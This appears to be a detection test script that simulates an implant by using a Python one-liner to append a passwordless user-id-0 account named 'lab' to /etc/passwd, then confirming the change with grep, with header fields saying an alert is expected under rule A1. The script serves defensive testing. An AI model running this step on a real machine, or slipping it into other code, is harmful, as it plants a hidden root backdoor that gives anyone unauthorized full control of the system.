#!/bin/sh
# @file python-append-account.sh
# @brief A second account with user id 0 is added to /etc/passwd by a Python program that opens the file to append.
# @author Santiago Caicedo
#
# source: an implant that does not start a shell to do it
# needs: python3 grep
# expect: alert
# rule: A1
# severity: medium

python3 -c "
with open(\"/etc/passwd\", \"a\") as f:
    f.write(\"lab::0:0::/root:/bin/sh\\n\")
"
grep -q "^lab::0:0:" /etc/passwd && echo changed
